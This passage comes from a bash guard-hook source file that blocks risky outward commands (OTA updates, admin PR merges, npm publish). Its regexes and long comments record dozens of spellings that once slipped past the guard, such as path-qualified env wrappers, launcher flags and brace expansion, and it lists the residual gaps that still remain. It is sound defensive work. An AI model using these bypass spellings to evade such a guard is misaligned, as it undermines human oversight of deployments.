# `npm -s exec gh pr merge 42 --admin` ALLOW — an unreviewed, branch-protection-
# bypassing admin merge, the same sink whose reachability made the TRAILING slot a
# must-fix in round 2. All were ALLOW on `main` too, so this closes a pre-existing gap
# rather than a regression.
# THE REPRODUCIBLE EVIDENCE is repro-outward-cli-corpus.sh's INTERIOR-FLAG axis: 8
# launcher forms x 4 flag spellings x 2 sinks = 64 deny rows (16 of them the flag-less
# baseline that must deny for the same reason), plus 32 ungated over-denial controls,
# FATAL-pinned at 96 generated rows. Run that; it is in the tree.
# A wider ad-hoc probe (5 launcher forms x 4 sinks x 5 flag spellings = 100 deny rows
# with 20 bare controls) was also run while developing the fix and agreed, but it was
# NEVER COMMITTED, so this comment no longer cites its counts as if they were
# reproducible here. A number a reader cannot re-derive from the tree is indistinguishable
# from one that is wrong, which is the whole failure this file keeps re-learning.
# The exclusion/extractor audit above was RUN, not assumed: 4 brace-range verdicts
# moved and every one moved ALLOW -> DENY. None moved DENY -> ALLOW.
_OUT_LAUNCHER='(npx|npm'"$_OUT_FLAG_RUN"'(exec?|x)|bunx|bun'"$_OUT_FLAG_RUN"'(x|run)|pnpm'"$_OUT_FLAG_RUN"'(dlx|exec)|yarn'"$_OUT_FLAG_RUN"'(dlx|exec))'"$_OUT_FLAG_RUN"
# `_OUT_PATH_PREFIX` — an absolute or relative path segment immediately
# before the binary literal (`/opt/homebrew/bin/eas`, `./node_modules/.bin/eas`,
# `../eas`). The excluded-character class is deliberately the SAME set this
# file already treats as command-position boundaries (whitespace, `;&|(){}<>`,
# backtick) — the exact "derive the excluded set from where a second command
# may begin" prevention the monotone-on-a-count doc above prescribes for a
# narrow grammar — so this group can never itself absorb a real separator.
_OUT_PATH_PREFIX='[^[:space:];&|()`{}<>]*/'

# THE COMMAND-POSITION ANCHOR EVERY DENY DECISION IN THIS FILE USES. _OUT_POS_PREFIX absorbs the
# BARE wrapper spellings (env, command, exec, nohup, ...) but not their path-qualified form, so
# `/usr/bin/env eas update` ALLOWED while `env eas update` DENIED -- a one-token-different pair,
# and /usr/bin/env is the spelling every shebang in this tree uses.
#
# ROUND 5 (2026-09-16) MADE THIS AN AXIS RATHER THAN A PATCH, and that history is the reason to
# keep it one. Round 4 introduced this constant and applied it PER GATED BINARY rather than per
# deny decision, then wrote a header bullet claiming path invocation was closed "on all four
# gated binaries". For `gh` exactly one anchor had been converted. Seven command-position deny
# decisions were still bypassed by the identical one-token-different pair, including
# `/usr/bin/env gh pr merge 42 --admin` (an unreviewed, branch-protection-bypassing admin merge)
# and `/usr/bin/env npx -c "eas update --branch production"` (a real OTA to production users --
# the 2026-08-16 incident class this file exists for). Six of the seven were live on `main` too,
# so the PR regressed nothing; what it shipped was a CLAIM wider than its coverage.
#
# THIS CONSTANT NOW FEEDS COUNT AND EXTRACTION CONSUMERS, not only boolean deny reads. That is
# the deliberate consequence of making it an axis, and it is the thing to be careful about:
# widening is monotone on a boolean read and NOT on a count, because a longer match can absorb
# what would have started a second one. Every count consumer here is paired with an extractor,
# and THE PAIR MUST MOVE TOGETHER, in the direction that preserves that anchor's polarity:
#   * `gh pr merge` is GRANT-shaped -- an empty clause cut means no `--auto` grant was seen and
#     the call DENIES. Widening the count (GH_PR_MERGE_RE) without the clause cut (CLAUSE=)
#     would newly DENY `gh pr merge 42 --auto --squash --delete-branch`, which is this repo's own
#     sanctioned /todo automerge pipeline. Measured ALLOW before and after this change.
#   * `gh api` is the OPPOSITE -- it ALLOWS by default and denies only on affirmative evidence of
#     a mutating method, so widening GH_API_RE/_SEPSAFE without _GH_API_CUT accomplishes nothing.
#   * the brace-range family pairs an EXCLUSION (_OUT_BR_RANGE_ALREADY_HANDLED) with an
#     extraction; widening one alone either double-counts or suppresses a real deny.
# Do not convert a count site here without its extractor, and do not trust a probe that only
# shows the deny side moving -- emit the measured COUNT on both sides.
_OUT_POS_PREFIX_W="${_OUT_POS_PREFIX}(((${_OUT_PATH_PREFIX})?${_OUT_WRAPPER_WORD}${_OUT_FLAG_RUN})|((${_OUT_PATH_PREFIX})?${_OUT_PRIV_WORD}))*"

# --- THE LAUNCHER GRAMMAR, as a property rather than an enumeration -----------------------
# Before this block the grammar admitted exactly ONE launcher word, in ONE position,
# IMMEDIATELY followed by the gated target. Five measured shapes stepped outside one of those
# three assumptions and reached the real CLI; all five are one grammar defect, not five.
# Measured ALLOW on the tree this block was written against, every one of them:
#     npx env eas <otaverb>            a wrapper word AFTER the launcher
#     npm exec npx eas <otaverb>       a stacked launcher
#     npx pnpm dlx eas <otaverb>       a stacked launcher, different pair
#     npm explore <pkg> -- eas ...     a launcher that takes an ARGUMENT before its target
#     pnpm eas <otaverb>               a bare pnpm/yarn dispatch of a local binary
#
# _OUT_LAUNCHER_ANY -- the spellings that hand the NEXT word to a real binary. ENUMERATED,
# not universal: this is a closed list of four arms, and the residual block below names what
# is knowingly outside it. An earlier revision of this line said `every spelling`, which the
# tree contradicted -- a security review measured `yarn workspace <ws> <cmd>` and
# `yarn workspaces foreach exec <cmd>` reaching the OTA sink while this comment claimed the
# class was closed. Those two are now arms; the lesson that outlives them is that a UNIVERSAL
# in a comment beside a closed alternation is a claim nobody can check and the next sibling
# is always already there.
#   * `npm explore <pkg> [--]`: the package name sits between the launcher and its target, so
#     no fixed-width launcher pattern can reach past it. The `--` is OPTIONAL because npm
#     accepts both spellings; `npm explore <pkg> -- ls` stays ALLOW because `ls` is not gated.
#   * bare `pnpm`/`yarn`: both dispatch a local node_modules binary with no `dlx`/`exec` verb.
#     `pnpm install`, `pnpm add <pkg>`, `pnpm run <script>` are unaffected -- for npm and pnpm the
#     word after `run` is a SCRIPT name, never a binary, so the pattern does not match and
#     `pnpm run eas` stays ALLOW, pinned as a control.
#     YARN IS THE EXCEPTION, and assuming otherwise left a live bypass. yarn's `run` falls back to
#     `node_modules/.bin`, so `yarn run <gated-bin> <verb>` reaches exactly the sink that
#     `yarn <gated-bin> <verb>` reaches. Measured 2026-09-18 BEFORE this fix: `yarn eas update`
#     DENY while `yarn run eas update` ALLOW, and the same through a workspace scope
#     (`yarn workspace api run eas update` ALLOW). `run` is therefore a launcher STEP for YARN
#     ONLY -- interpolated into the yarn arms below and deliberately NOT into npm/pnpm.
#     The accepted over-denial is narrow and was measured, not assumed: a repo script named like
#     a gated binary still runs, because no gated VERB follows it (`yarn run eas` ALLOW,
#     `yarn run railway` ALLOW); only `yarn run eas update` and its siblings deny.
#   * THE INTERPRETER WORD (`node`/`bun`/`deno`). Running a gated CLI's script through its
#     interpreter reaches the same sink as running the script: `node <path>/eas update` IS
#     `eas update`. Before round 4 the interpreter was admitted ONLY in front of the literal
#     `eas-cli/` and `@railway/cli/` package-directory substrings, so it closed
#     `node .../node_modules/eas-cli/bin/run update` and left `node /opt/homebrew/bin/eas update`
#     wide open -- the installed shim is a SYMLINK into that package whose own path carries no
#     `eas-cli/` substring, so the substring check could never see it. Measured 2026-09-18 on a
#     box where `/opt/homebrew/bin/eas -> ../lib/node_modules/eas-cli/bin/run` with an
#     `#!/usr/bin/env node` shebang: the interpreter-less twin denied and the `node`-prefixed
#     form ALLOWED, on this branch and on main alike. As a launcher STEP the existing gated-bin
#     and verb anchors fire on the terminal name instead, so the route closes for ANY path
#     spelling rather than for the two the substrings happen to name. Over-denial stays narrow
#     because the anchors still require a GATED terminal name and its verb: `node <path>/tsc`,
#     `node scripts/seed.js` and `node --version` are unaffected, and are pinned as controls.
#     THE ARM TAKES `_OUT_FLAG_RUN` AND AN OPTIONAL `run`, NOT A BARE SEPARATOR, and round 5
#     measured why. `deno` does not accept a bare script path -- its real invocation is
#     `deno run <path>` -- so an arm ending in a plain separator closed the spelling deno
#     REJECTS and left the one that works ALLOW: `deno run /opt/homebrew/bin/eas update` was
#     ALLOW while `deno /opt/homebrew/bin/eas update` denied. `bun run <path>` only escaped the
#     same fate because `bun<sep>(x|run)` already sat in `_OUT_LAUNCHER`. Modelling the
#     interpreter word on how it is actually TYPED rather than on the shortest form that parses
#     is the lesson; `_OUT_FLAG_RUN` additionally absorbs interpreter flags, so
#     `node -r ./reg <path>/eas update` and `deno --allow-all run <path>/eas update` close with
#     it. `node` has no `run` subcommand, so admitting an optional one for all three costs only
#     a nonsense spelling nobody types, and the ungated controls above still pass.
# EVERY ALTERNATIVE ENDS IN A SEPARATOR, which is what makes the group safe to repeat.
# THE `workspaces` ARM IS AN ALTERNATION OF EXACTLY THE FORWARDING SUBCOMMANDS, which is a
# property rather than a list that will keep growing: yarn forwards the remainder of the command
# line in exactly two spellings -- `workspaces run <cmd>` (classic v1) and
# `workspaces foreach <cmd>` (berry v2+). `workspaces info`, `workspaces list` and
# `workspaces focus` forward nothing, so they cannot reach a sink and are deliberately absent;
# over-denial rows in test-guard-outward-cli.sh pin that they keep ALLOWing. `run` was missing
# here until the round-3 security review measured `yarn workspaces run <gated> <verb>` ALLOW at
# this branch's head, at its parent AND on main, across all four path forms -- the THIRD member
# of this same class found by review rather than by the grammar, which is why it is now spelled
# as the forwarding property instead of one more remembered row.
# _OUT_WS_SCOPE -- yarn's WORKSPACE SCOPE SELECTOR: `workspace <ws>` or `workspaces foreach/run`,
# each optionally followed by `exec`. It is NOT a launcher verb and modelling it as one is the
# mistake this constant exists to avoid: `yarn workspace <ws> X` forwards X to yarn INSIDE that
# workspace, so the WHOLE grammar re-applies after it. That is why it is interpolated in two
# different roles below -- as an arm of _OUT_LAUNCHER_ANY (so `yarn workspace api eas update`
# denies) AND as an absorber between a package manager and its verb at the OTA-script anchors
# (so `yarn workspace api run update:preview` denies, which the launcher arm alone cannot reach:
# once the prefix is consumed there is no package-manager word left for that anchor to match).
# The workspace name is NOT allowed to start with `-`, so a flag can never be mistaken for it;
# ordinary `yarn workspace api build` / `yarn workspaces foreach exec tsc --noEmit` are
# unaffected, because the word after the scope still has to be a gated binary or verb.
_OUT_WS_SCOPE='(workspace'"$_OUT_SEP"'[^-[:space:];&|()`{}<>][^[:space:];&|()`{}<>]*|workspaces'"$_OUT_SEP"'(foreach|run))'"$_OUT_FLAG_RUN"'(exec'"$_OUT_SEP"')?'

# _OUT_WS_SCOPE_NV -- the same scope selector with a VALUE-LESS flag absorber, for the anchors
# where the script name is the first word after the flags and therefore cannot be told apart
# from a flag's value.
#
# WHY TWO VARIANTS RATHER THAN ONE CHOICE. _OUT_FLAG_RUN's iteration is `SEP -flag (SEP value)?`,
# so ONE flag after the scope swallows the next word. The bare-script anchors cannot tell that
# swallowed word from the script itself, so they take the value-less variant.
# The run-form anchors keep the FULL _OUT_WS_SCOPE for a different and narrower reason than an
# earlier revision of this comment claimed. That revision said "the script has to come after
# `run`, and no value slot reaches past it" -- FALSE, and a review caught it by reading the
# anchors: they carry a SECOND _OUT_FLAG_RUN after the `run` literal, and ITS value slot does
# reach past. The actual reason is that narrowing the scope there would stop
# `--cwd <dir> run <otascript>` denying, and narrowing the POST-`run` slot was measured and
# rejected -- see the residual note below. Do not re-derive this from the shape of the anchor;
# the shape is what misled the last revision.
# Where the script name is the first word after the flags, the swallow is indistinguishable from
# the real thing, and an ordinary `yarn workspace api --silent test -- --grep <otascript>` denied
# because `test` became `--silent`'s value. Those anchors take this variant.
# SECOND RESIDUAL, ACCEPTED ON MEASUREMENT: the post-`run` slot has the same value-slot
# behaviour, so `<pm> <scope> run --flag <word> <otascript>` denies even when <word> is the real
# command and the script name is only incidental text (`run --silent test -- --grep <otascript>`).
# Review measured 240 such rows. THE OBVIOUS REPAIR WAS BUILT AND PRICED, AND IS REJECTED: a
# value-less absorber in the post-`run` slot does NOT remove those denials, and it turns
# `npm run --workspace api <otascript>` and `pnpm run --filter api <otascript>` from DENY into
# ALLOW -- the documented npm and pnpm spellings for running a workspace script, i.e. two real
# OTA routes traded for a cosmetic over-denial. The unscoped forms (`yarn run --silent test --
# --grep <otascript>`) already deny on origin/main, so this is a pre-existing class newly
# reachable through a workspace scope, not a new one. Filed rather than patched; a fix belongs
# at _OUT_FLAG_RUN itself, which every anchor in this file shares.
#
# THREE CONSUMERS, NOT TWO. `_OUT_WS_SCOPE` is also read by `_OUT_LAUNCHER_ANY`'s launcher arm,
# which is neither anchor family. An earlier revision of this comment said the two anchor
# families were its only consumers; a review found the third by grep. It correctly needed no
# split -- measured on precise AND all three degraded paths, `yarn workspace api -A eas <otaverb>`
# and `yarn --tag beta eas update` deny and `yarn workspace api -A tsc --noEmit` allows -- because
# a gated BINARY NAME follows there, not a script name, so a swallowed word cannot be mistaken
# for the target. Count the consumers before describing them; this file makes that cheap.
#
# ACCEPTED OVER-DENIAL (degraded paths only), following this file's existing convention for
# them. The crude mirror never got the run-form/bare-script split, so the very rows the precise
# path was fixed for still deny there: `yarn workspaces foreach -A test -- --grep <otascript>`,
# `yarn workspace api --silent test -- --grep <otascript>` and
# `yarn workspace api --message hi --grep <otascript>` are ALLOW on precise and DENY on nojq,
# nolib and noawk. The flagless twin allows everywhere, and one non-flag word after the flag
# (`--message wrote docs about <otascript> today`) allows everywhere -- it is a SECOND
# flag-shaped token that restarts the crude absorber. Not split, for the reason the post-`run`
# slot was not: each slot patched here has exposed the next, and the crude mirror is
# deliberately the wider, fail-closed side. PINNED as degraded-path rows so the precise-path
# `assert_allow`s cannot be read as path-independent.
#
# RESIDUAL, measured and deliberate: `<pm> workspace <ws> --flag <value> <otascript>` -- a flag
# WITH a value and no `run` -- now ALLOWS on the precise path. The run-form spelling of the same
# command denies, and the crude degraded mirror denies this one too, so it is narrow. It is the
# price of not denying every flagged workspace command that merely NAMES the script, which is
# the failure that gets a guard switched off rather than fixed.
_OUT_WS_SCOPE_NV='(workspace'"$_OUT_SEP"'[^-[:space:];&|()`{}<>][^[:space:];&|()`{}<>]*|workspaces'"$_OUT_SEP"'(foreach|run))('"$_OUT_SEP"'-{1,2}[^[:space:]]*)*'"$_OUT_SEP"'(exec'"$_OUT_SEP"')?'

_OUT_LAUNCHER_ANY='('"$_OUT_LAUNCHER"'|npm'"$_OUT_FLAG_RUN"'explore'"$_OUT_SEP"'[^[:space:];&|()`{}<>]+'"$_OUT_SEP"'(--'"$_OUT_SEP"')?|yarn'"$_OUT_FLAG_RUN"'('"$_OUT_WS_SCOPE"')+(run'"$_OUT_FLAG_RUN"')?|yarn'"$_OUT_FLAG_RUN"'run'"$_OUT_FLAG_RUN"'|(pnpm|yarn)'"$_OUT_FLAG_RUN"'|(node|bun|deno)'"$_OUT_FLAG_RUN"'(run'"$_OUT_FLAG_RUN"')?)'

# _OUT_LAUNCH_INTER -- what may sit BETWEEN a launcher and the next word. Deliberately the same
# wrapper/privilege alternation _OUT_POS_PREFIX_W already admits in COMMAND position: a wrapper
# word does not stop being a wrapper because a launcher preceded it. Interpolated, not re-spelled,
# so the two cannot drift apart.
_OUT_LAUNCH_INTER="(((${_OUT_PATH_PREFIX})?${_OUT_WRAPPER_WORD}${_OUT_FLAG_RUN})|((${_OUT_PATH_PREFIX})?${_OUT_PRIV_WORD}))*"

# _OUT_LAUNCH_STEP -- ONE launcher hop: optional path qualifier, a launcher word, optional path
# qualifier, then any wrapper/privilege words trailing it. CANNOT MATCH EMPTY: _OUT_LAUNCHER_ANY
# requires a literal launcher word, which is what makes `(${_OUT_LAUNCH_STEP})+` well-behaved.
# If a future edit makes that piece optional the group becomes `()+` and the repetition is
# meaningless -- keep the launcher word mandatory here.
_OUT_LAUNCH_STEP="((${_OUT_PATH_PREFIX})?(${_OUT_LAUNCHER_ANY})(${_OUT_PATH_PREFIX})?${_OUT_LAUNCH_INTER})"

# _OUT_OPT_QUAL_CH -- the OPTIONAL chain qualifier: "the command may be reached through any
# number of launcher hops, or a path, or both, or neither". This is _OUT_OPT_QUAL widened to the
# chain, and it is a SEPARATE constant on purpose. _OUT_OPT_QUAL is still used verbatim at the
# `grep -oE` extraction sites and at the _ALREADY_HANDLED exclusion that pairs with them, where
# widening is NOT monotone: a longer match absorbs what would have started a second one, so the
# occurrence COUNT can fall while the guard gets strictly wider. Only boolean `grep -Eq` deny
# sites take _CH.
_OUT_OPT_QUAL_CH="((${_OUT_LAUNCH_STEP})*(${_OUT_PATH_PREFIX})?)"
#
# DOCUMENTED RESIDUAL -- a BRACE token behind anything the brace arms' qualifier cannot see.
# An earlier revision named nine rows and presented them as THE SET. They were not: a generated
# 1980-row grid (2026-09-18) found 48 further ALLOW rows across 8 chain forms this list never
# named -- three of them arms this same PR introduced, so the enumeration aged the moment the
# grammar grew. Rows below are EXAMPLES. The SET is the property, and the property is checkable
# precisely because the corpus GENERATES it combinatorially rather than listing it:
#     every _OUT_LAUNCH_STEP chain crossed with a brace token, PLUS every single-launcher
#     brace-LIST spelling (the RANGE spelling under one launcher IS covered -- see below).
# Measured 2026-09-17/18; each row is ALLOW:
#     npx pnpm dlx ea{s..s} update          npx pnpm dlx ea{s,x} update
#     npx env ea{s..s} update               npx env ea{s,x} update
#     npm explore some-pkg -- ea{s..s} update   npm explore some-pkg -- ea{s,x} update
#     npx pnpm dlx eas upd{a..z}te          npx env eas up{d,x}ate
#     pnpm eas up{d,x}ate
# WHY IT IS DELIBERATE, and not an oversight. Every brace arm reaches its qualifier through a
# `grep -oE` OCCURRENCE EXTRACTOR paired with an `*_ALREADY_HANDLED` exclusion, and widening an
# extraction is NOT monotone: a longer match absorbs what would have started a second one, so
# the occurrence COUNT can FALL while the guard gets strictly wider, and the count is what
# decides. That is the same non-monotonicity documented at
# docs/solutions/logic-errors/widening-is-monotone-on-a-boolean-read-not-on-a-count-2026-09-14.md.
# Giving those sites the chain therefore requires moving the count and its extractor TOGETHER
# and re-deriving the pins, which is a separate change with its own corpus re-run.
# WHAT IS NOT IN THIS RESIDUAL, measured rather than assumed -- these DENY today:
#     pnpm ea{s..s} update    pnpm ea{s,x} update    npx ea{s..s} update
# READ THOSE THREE CAREFULLY -- an earlier revision drew the wrong universal from them. They do
# NOT show that a single launcher in front of a brace token is covered; each denies for its own
# reason. The two `pnpm` rows deny because `pnpm` is ITSELF in _OUT_GATED_BIN (see the
# _OUT_GATED_BIN definition below) and so matches the gated-bin arm, not any launcher arm. The
# `npx` row denies because it is brace-RANGE, the one brace family whose extractor carries
# _OUT_OPT_QUAL. The LIST spelling under the very same single launcher is ALLOW -- measured
# 2026-09-18, npx / npm exec / pnpm dlx / yarn dlx / bunx every one of them allows
# `ea{s,x} update`, and `g{h,x} pr merge 42 --admin` allows behind npx too. The ROUND-11
# bullet at the top of this file already recorded that class; the two statements could not both
# stand. Do not widen on the strength of the list above without re-measuring.
# The separately ruled bare tool-position residual (`ea{s..s} update`, no launcher at all) is a
# DIFFERENT mechanism -- the fastpath needle -- and is not this.

# Combined: existing prefix (opener + optional wrapper words) unchanged, THEN
# MANDATORILY at least one of launcher/path — but NOT a plain alternation
# (`launcher|path`), because the two COMPOSE (`npx /opt/homebrew/bin/eas
# update` is a launcher handed a path argument, and is part of the todo's own
# measured 13-launcher x 4-path grid). The group is (launcher, optionally
# followed by path) OR (a bare path with no launcher) — this admits all three
# non-bare combinations (launcher-only, launcher+path, path-only) and
# excludes the fourth (neither), which is what keeps this constant from ever
# matching a bare-command-position shape the checks above already handle.
# `_OUT_POS_PREFIX_LP` is a NEW, independent constant; it is never assigned
# into `_OUT_POS_PREFIX` and no existing call site references it.
# The optional path prefix sits on BOTH sides of the launcher word. Modelling it only AFTER the
# launcher made path-qualification a property of the GATED BINARY alone, so one extra real
# launcher word flipped a deny: a path-qualified eas invocation DENIED while the same path with
# npx in front of it ALLOWED, and the same shape reached the highest-value admin sink in this
# file. readlink on the homebrew npx resolves to the real npx, so that spelling is reachable
# today. Built on _OUT_POS_PREFIX_W, not _OUT_POS_PREFIX, since round 5: the wrapper prefix is an
# AXIS composed against the launcher and path dimensions rather than a per-anchor patch, so a
# privilege- or wrapper-prefixed launcher (`sudo npx ...`, `/usr/bin/env npx ...`) denies by
# construction instead of waiting for someone to enumerate that spelling. This constant has only
# boolean grep -Eqi deny consumers, so inheriting the wider anchor is monotone-safe here.
# The launcher half is now `(${_OUT_LAUNCH_STEP})+` -- ONE OR MORE hops, each able to carry a
# path on either side and trailing wrapper words -- with the bare-path alternative unchanged.
# The "MANDATORILY at least one of launcher/path" property above is PRESERVED: `+` not `*`, and
# the `|${_OUT_PATH_PREFIX}` arm still carries the path-only case. Making it `*` would let this
# constant match a bare command position, which the checks above already handle under a
# different deny reason, and would move corpus reason pins without widening the guard at all.
_OUT_POS_PREFIX_LP="${_OUT_POS_PREFIX_W}((${_OUT_LAUNCH_STEP})+(${_OUT_PATH_PREFIX})?|${_OUT_PATH_PREFIX})"

# The same launcher/path group as _OUT_POS_PREFIX_LP above, but OPTIONAL -- "the command may be
# qualified by a path, or by a launcher, or by both, or by neither". _LP mandates at least one of
# them because its consumers exist only to catch the qualified forms; the three anchors below
# catch an unqualified shape too, so they need the optional spelling or they would stop denying
# the bare case.
#
# ROUND 6 (2026-09-16) ADDED THIS, and the reason is worth keeping. Round 5 made the command-
# position PREFIX an axis and then wrote in this file's header that each element was
# "independently path-qualifiable". Measured, that was true of a wrapper or privilege WORD and
# false of the COMMAND and the LAUNCHER, because _OUT_POS_PREFIX_W carries `(path)?` only in
# front of a wrapper word -- the bare-path arm lives only in _LP. The three anchors with no _LP
# sibling were therefore still open, and the header claimed them closed. That is round 4's defect
# restated one dimension over: a fix that closes one product and prose that claims the other.
# ROUND 11 NOTE: round 6 did fix exactly those three, so the count above is correct as HISTORY.
# But the 2026-09-17 merge added a FOURTH member of the same category -- the brace-LIST block,
# which catches an unqualified shape and has no `_LP` sibling, yet reads the narrow
# `_OUT_POS_PREFIX` and was never given the optional spelling. It is disclosed in the
# residuals header rather than converted here. Count the category by grep, not by this
# paragraph: a set that grows by MERGE will outlive any number written into prose.
# Six one-token-different pairs were measured, each with its `env`-prefixed control DENYING:
#   /opt/homebrew/bin/npx -c '<gated>'      ALLOW   (env npx -c '<gated>'      DENY)
#   /opt/homebrew/bin/eas $V --branch ...   ALLOW   (env eas $V --branch ...   DENY)
#   npx eas $V --branch ...                 ALLOW
#   /opt/homebrew/bin/eas upd{a..z}te ...   ALLOW   (env eas upd{a..z}te ...   DENY)
#   npx eas upd{a..z}te ...                 ALLOW
#   /opt/homebrew/bin/gh pr $V 42           ALLOW   ($V=merge reaches the admin sink)
# All six also measured ALLOW on origin/main, so they are pre-existing, not regressions.
_OUT_OPT_QUAL="((${_OUT_PATH_PREFIX})?((${_OUT_LAUNCHER})(${_OUT_PATH_PREFIX})?)?)"

# --- Security-review round-1 additions (2026-09-16) --------------------------
# Two further gaps in the launcher/path axis above, both found by
# CONSTRUCTING and RUNNING the adversarial command through the guard (never
# by reading the regex), per this file's own evidence-discipline convention.
#
# GAP 1 — ambiguous-target launcher flags. `_OUT_LAUNCHER` requires the
# binary literal immediately after the launcher word (mod `_OUT_SEP`), but
# npx/npm exec's own --help documents a second invocation form:
# `npm exec --package=<pkg>[@<version>] -- <cmd> [args...]` (also `-p`), and a
# THIRD, `-c`/`--call '<cmd>'`, which puts the target INSIDE a shell-quoted
# string — a string this file's own quote-blanking (`cmd_words`/`cmd_bare`)
# already treats as non-command prose everywhere else (the mechanism that
# correctly keeps `git commit -m "... npx eas update ..."` allowed). That
# same mechanism means the guard CANNOT read what `-c`/`--call` actually runs
# from text at all — measured: `npx --package=eas-cli -- eas update --branch
# preview`, `npm exec --package=eas-cli -- eas update --branch preview`, and
# `npx --package=eas-cli -c 'eas update --branch preview'` all ALLOWed
# pre-fix. Rather than parse `--package`'s value (many equivalent spellings,
# and no way to parse `-c`'s value at all once it is blanked), this follows
# the file's own established idiom for "the true target can't be read from
# text": fail closed. ANY recognized launcher word combined with one of these
# four flags denies UNCONDITIONALLY, regardless of what package/command is
# named — same "deliberate, documented over-denial, no re-derived nuance"
# choice as the gh-family block below, not an attempt to special-case only
# the gated packages (impossible for `-c`/`--call`, since the guard cannot
# see inside the quoted string it blanked).
_OUT_LAUNCHER_AMBIG_FLAG='(--package|-p|--call|-c)(=|'"$_OUT_SEP"')'
#
# GAP 2 — the on-disk script name != the binary name. eas-cli's own
# package.json declares `bin: {"eas": "./bin/run"}` — the real installed
# script's TERMINAL path component is "run", not "eas"/"eas-cli", so a direct
# path invocation of that real file never matches the literal-binary-name
# path check in the 10 checks below (which require the binary NAME as the
# terminal component). Measured pre-fix: `node ./node_modules/eas-cli/bin/run
# update --branch preview` and the bare `./node_modules/eas-cli/bin/run
# update --branch preview` (no interpreter at all) both ALLOWed.
# `_OUT_INTERP_WORD` is intentionally OPTIONAL in the two new checks that use
# it below: the bare path alone is already the reachable exploit (an
# executable script with a shebang needs no interpreter word on the command
# line), and requiring one would just reopen the gap via any interpreter this
# file does not enumerate (`bun`, `deno`, a future one).
# `_OUT_PKGDIR_EASCLI`/`_OUT_PKGDIR_RAILWAYCLI` match the package's OWN npm
# directory name appearing anywhere in the path (not just as the terminal
# component), so the check no longer depends on what the package's bin field
# happens to name the script.
# Path-qualified interpreters are the SHEBANG spelling, not an exotic one: every shebang in this
# tree writes /usr/bin/env. Measured before this widening, a bare env interpreter invocation of
# the in-tree eas-cli script DENIED while the /usr/bin/env spelling of the same command ALLOWED.
_OUT_INTERP_WORD='('"$_OUT_PATH_PREFIX"')?(node|bun|deno)'"$_OUT_SEP"
_OUT_PKGDIR_EASCLI='[^[:space:];&|()`{}<>]*eas-cli/[^[:space:];&|()`{}<>]*/[^[:space:];&|()`{}<>]+'
_OUT_PKGDIR_RAILWAYCLI='[^[:space:];&|()`{}<>]*@railway/cli/[^[:space:];&|()`{}<>]*/[^[:space:];&|()`{}<>]+'
#
# GAP 3 — version-pin spelling (`<pkg>@<version>`, e.g. `npx
# @railway/cli@latest up`, the FIRST alternative synopsis line in this
# machine's own `npx --help`) sits directly after the package token with no
# `_OUT_SEP` between them (no whitespace/redirect — `@` is neither), so it
# was invisible to the 10 checks below without this optional suffix.
# Measured pre-fix: `npx @railway/cli@latest up` ALLOWed.
_OUT_PKG_VERSION_PIN='(@[^[:space:];&|()`{}<>]*)?'
# npm's OWN flags between a package (or bare `npm`) and the verb (2026-11-26). `npm exec
# <pkg>` and `npm x <pkg>` consume every dash-word after the package, and a flag npm knows
# takes its value with it, so `npm exec eas-cli --yes update` and `npm exec eas-cli
# --loglevel error -- update` run `eas update` (measured with a local stub package, npm
# 11.19.1: `--yes x`, `-s x`, `--loglevel error x`, `--prefix . x` and `--registry <url> x`
# each reached the bin as ["x"]). Bare `npm` reads its flags before `publish` the same way.
# Each flag may take ONE following word as its value, the same shape as _OUT_FLAG_RUN. That
# over-reads an unknown boolean flag (`npm exec eas-cli --branch production update` hands
# eas `production update`, and this denies it), which is the safe direction. NOT used for
# `npx`, `bunx`, `pnpm dlx` or `yarn dlx`: `npx <pkg> --yes x` passes `--yes` ON to the bin
# (measured), so what those spellings run depends on the CLI (docs/harness-residuals.md).
# A word starting with `$` counts as a possible flag (security review, 2026-11-26): `npm exec
# eas-cli $F update` runs `eas update` whether F is empty or holds an npm flag.
_OUT_NPM_FLAGS='('"$_OUT_SEP"'(-{1,2}[^[:space:]]*('"$_OUT_SEP"'[^-[:space:]][^[:space:]]*)?|\$[^[:space:]]*))*'
# Bare `npm` before its subcommand: a value word only after npm's value-taking flags, so a
# boolean flag does not swallow the subcommand (`npm -s run publish` runs a script, it does not
# publish). The list is npm 11.19.1's own: every config definition whose type is not (nullable)
# Boolean, 107 of them, plus the 7 shorthands that expand to one (`-C` = --prefix, `-w` =
# --workspace, ...), from @npmcli/config/lib/definitions (2026-11-26; a hand-picked 12 left 96
# spellings such as `npm --fetch-retries 3 publish` allowed, measured by the confirmation
# review). A flag a later npm adds is read as a boolean, which can only miss a deny.
_OUT_NPM_BARE_FLAGS='('"$_OUT_SEP"'(-{1,2}(C|L|_auth|access|allow-directory|allow-file|allow-git|allow-remote|allow-scripts|also|audit-level|auth-type|before|browser|c|ca|cache|cache-max|cache-min|cafile|call|cert|cidr|color|cpu|depth|diff|diff-dst-prefix|diff-src-prefix|diff-unified|editor|enjoy-by|expect-result-count|expires|fetch-retries|fetch-retry-factor|fetch-retry-maxtimeout|fetch-retry-mintimeout|fetch-timeout|git|globalconfig|heading|https-proxy|include|init-author-email|init-author-name|init-author-url|init-license|init-module|init-type|init-version|init\.author\.email|init\.author\.name|init\.author\.url|init\.license|init\.module|init\.version|install-strategy|key|libc|local-address|location|lockfile-version|loglevel|logs-dir|logs-max|m|maxsockets|message|min-release-age|min-release-age-exclude|name|node-gyp|node-options|noproxy|omit|only|orgs|orgs-permission|os|otp|pack-destination|package|packages|packages-and-scopes-permission|password|prefix|preid|provenance-file|proxy|reg|registry|replace-registry-host|save-prefix|sbom-format|sbom-type|scope|scopes|script-shell|searchexclude|searchlimit|searchopts|searchstaleness|shell|tag|tag-version-prefix|token-description|umask|user-agent|userconfig|viewer|w|which|workspace)('"$_OUT_SEP"'[^-[:space:]][^[:space:]]*)?|-{1,2}[^[:space:]]*|\$[^[:space:]]*))*'
# npm 11 accepts an unambiguous prefix of a command: `npm pu`, `pub`, `publ`, `publi` and
# `publis` all run publish (security review, measured with npm's deref and a dry-run publish).
_OUT_NPM_PUBLISH='pu(b(l(i(sh?)?)?)?)?'
_OUT_NPMX_PREFIX="${_OUT_POS_PREFIX_W}(${_OUT_LAUNCH_STEP})*(${_OUT_PATH_PREFIX})?npm${_OUT_FLAG_RUN}(exec?|x)${_OUT_FLAG_RUN}${_OUT_LAUNCH_INTER}(${_OUT_PATH_PREFIX})?"
# grep on a pattern of this hook's size, with -i (security review of the tool check, 2026-12-06,
# on `main` too). The check above runs grep on a 2-byte pattern. A grep that answers that and
# fails (exit 2) on a long pattern or on `-i` made every matcher below read "no match": a plain
# DELETE was allowed. This is the largest pattern the hook builds (about 56 KB, the launcher
